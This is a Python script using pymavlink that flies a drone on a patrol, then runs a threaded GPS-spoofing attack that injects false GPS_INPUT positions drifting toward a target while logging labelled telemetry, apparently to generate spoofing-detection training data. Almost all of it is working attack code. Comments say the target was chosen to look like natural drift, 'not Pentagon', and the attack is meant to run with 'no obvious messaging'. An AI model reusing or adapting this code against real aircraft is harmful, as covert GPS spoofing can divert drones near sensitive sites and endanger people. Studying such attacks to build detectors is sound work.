from pymavlink import mavutil
import time, math, threading, csv, os
from datetime import datetime

CONNECTION  = 'udpin:0.0.0.0:14555'
ALTITUDE    = 50
WAYPOINTS   = [(38.8200,-76.8700),(38.8200,-76.8500),(38.8050,-76.8500),(38.8050,-76.8700)]
START_LAT   = 38.8117
START_LON   = -76.8644

# Subtle target — only 3km off course, not Pentagon
# Looks like natural GPS drift not an obvious attack
TARGET_LAT  = 38.8350
TARGET_LON  = -76.9100
DRIFT_STEPS = 300
FLOOD_HZ    = 0.02
LOG_FILE    = 'data/live_telemetry.csv'

HEADERS = ['timestamp','label','lat','lon','alt','relative_alt',
           'vx','vy','vz','roll','pitch','yaw','rollspeed','pitchspeed','yawspeed',
           'xacc','yacc','zacc','xgyro','ygyro','zgyro',
           'press_abs','temperature','fix_type','satellites_visible',
           'spoofed_lat','spoofed_lon','attack_active']

spoof_lat  = START_LAT
spoof_lon  = START_LON
flooding   = False
keep_going = True

def flood_thread_fn(d):
    global spoof_lat, spoof_lon, flooding, keep_going
    while keep_going:
        if flooding:
            try:
                d.mav.gps_input_send(
                    int(time.time()*1e6), 0,
                    (mavutil.mavlink.GPS_INPUT_IGNORE_FLAG_VEL_HORIZ |
                     mavutil.mavlink.GPS_INPUT_IGNORE_FLAG_VEL_VERT |
                     mavutil.mavlink.GPS_INPUT_IGNORE_FLAG_SPEED_ACCURACY),
                    0, 0, 0,
                    int(spoof_lat*1e7), int(spoof_lon*1e7),
                    float(ALTITUDE), 1.0, 1.0, 0, 0, 0, 0, 10, 0)
            except: pass
        time.sleep(FLOOD_HZ)

def fly_to(d, lat, lon, alt):
    d.mav.send(mavutil.mavlink.MAVLink_set_position_target_global_int_message(
        0, d.target_system, d.target_component,
        mavutil.mavlink.MAV_FRAME_GLOBAL_RELATIVE_ALT_INT,
        0b0000111111111000,
        int(lat*1e7), int(lon*1e7), alt,
        0,0,0, 0,0,0, 0,0))

def get_dist(d, tlat, tlon):
    m = d.recv_match(type='GLOBAL_POSITION_INT', blocking=True, timeout=2)
    if not m: return 999
    R=6371000
    p1,p2=math.radians(m.lat/1e7),math.radians(tlat)
    dp=math.radians(tlat-m.lat/1e7)
    dl=math.radians(tlon-m.lon/1e7)
    a=math.sin(dp/2)**2+math.cos(p1)*math.cos(p2)*math.sin(dl/2)**2
    return R*2*math.atan2(math.sqrt(a),math.sqrt(1-a))

def get_tel(d, label, slat=None, slon=None):
    row = {h: None for h in HEADERS}
    row['timestamp'] = datetime.utcnow().isoformat()
    row['label'] = label
    row['attack_active'] = int(flooding)
    row['spoofed_lat'] = slat
    row['spoofed_lon'] = slon
    for mt in ['GLOBAL_POSITION_INT','ATTITUDE','RAW_IMU','SCALED_PRESSURE','GPS_RAW_INT']:
        m = d.recv_match(type=mt, blocking=True, timeout=0.2)
        if not m: continue
        if mt=='GLOBAL_POSITION_INT':
            row.update(lat=m.lat/1e7,lon=m.lon/1e7,
                      alt=m.alt/1000,relative_alt=m.relative_alt/1000,
                      vx=m.vx/100,vy=m.vy/100,vz=m.vz/100)
        elif mt=='ATTITUDE':
            row.update(roll=round(math.degrees(m.roll),3),
                      pitch=round(math.degrees(m.pitch),3),
                      yaw=round(math.degrees(m.yaw),3),
                      rollspeed=round(m.rollspeed,4),
                      pitchspeed=round(m.pitchspeed,4),
                      yawspeed=round(m.yawspeed,4))
        elif mt=='RAW_IMU':
            row.update(xacc=m.xacc,yacc=m.yacc,zacc=m.zacc,
                      xgyro=m.xgyro,ygyro=m.ygyro,zgyro=m.zgyro)
        elif mt=='SCALED_PRESSURE':
            row.update(press_abs=m.press_abs,temperature=m.temperature/100)
        elif mt=='GPS_RAW_INT':
            row.update(fix_type=m.fix_type,satellites_visible=m.satellites_visible)
    return row

def run():
    global spoof_lat, spoof_lon, flooding, keep_going

    print("""
╔══════════════════════════════════════════════╗
║        SKYWATCH — MISSION ACTIVE             ║
╚══════════════════════════════════════════════╝
    """)

    print("[SKYWATCH] Connecting...")
    d = mavutil.mavlink_connection(CONNECTION)
    d.wait_heartbeat()
    print(f"[SKYWATCH] Online — System {d.target_system}")

    threading.Thread(target=flood_thread_fn, args=(d,), daemon=True).start()

    os.makedirs('data', exist_ok=True)
    new_file = not os.path.exists(LOG_FILE) or os.path.getsize(LOG_FILE)==0
    f = open(LOG_FILE, 'a', newline='')
    w = csv.DictWriter(f, fieldnames=HEADERS)
    if new_file: w.writeheader()

    rows = 0
    try:
        d.set_mode('GUIDED')
        time.sleep(1)
        d.mav.command_long_send(d.target_system, d.target_component,
            mavutil.mavlink.MAV_CMD_COMPONENT_ARM_DISARM, 0,1,0,0,0,0,0,0)
        print("[SKYWATCH] Arming...")
        time.sleep(3)
        d.mav.command_long_send(d.target_system, d.target_component,
            mavutil.mavlink.MAV_CMD_NAV_TAKEOFF, 0,0,0,0,0,0,0,ALTITUDE)
        print("[SKYWATCH] Airborne")
        time.sleep(10)

        print("[SKYWATCH] Patrol active...")
        fly_to(d, WAYPOINTS[0][0], WAYPOINTS[0][1], ALTITUDE)
        while True:
            dist = get_dist(d, WAYPOINTS[0][0], WAYPOINTS[0][1])
            row = get_tel(d, 'normal')
            w.writerow(row); f.flush(); rows+=1
            print(f"[SKYWATCH] En route — {dist:.0f}m to checkpoint | rows:{rows}", end='\r')
            if dist < 8:
                print(f"\n[SKYWATCH] Checkpoint reached")
                break
            time.sleep(0.4)

        # ATTACK — no obvious messaging
        flooding = True
        for step in range(DRIFT_STEPS):
            ratio = step / DRIFT_STEPS
            spoof_lat = START_LAT + (TARGET_LAT - START_LAT) * ratio
            spoof_lon = START_LON + (TARGET_LON - START_LON) * ratio
            if step % 10 == 0:
                fly_to(d, TARGET_LAT, TARGET_LON, ALTITUDE)
            row = get_tel(d, 'gps_spoof', spoof_lat, spoof_lon)
            w.writerow(row); f.flush(); rows+=1
            print(f"[SKYWATCH] Step {step+1}/{DRIFT_STEPS} | rows:{rows}", end='\r')
            time.sleep(0.5)

        flooding = False
        print(f"\n[SKYWATCH] Nominal — logging recovery...")
        start = time.time()
        while time.time() - start < 20:
            row = get_tel(d, 'post_attack')
            w.writerow(row); f.flush(); rows+=1
            time.sleep(0.4)

    except KeyboardInterrupt:
        print("\n[SKYWATCH] Terminated")
    finally:
        keep_going = False
        f.close()
        print(f"[SKYWATCH] Mission complete — {rows} rows logged")

if __name__ == '__main__':
    run()
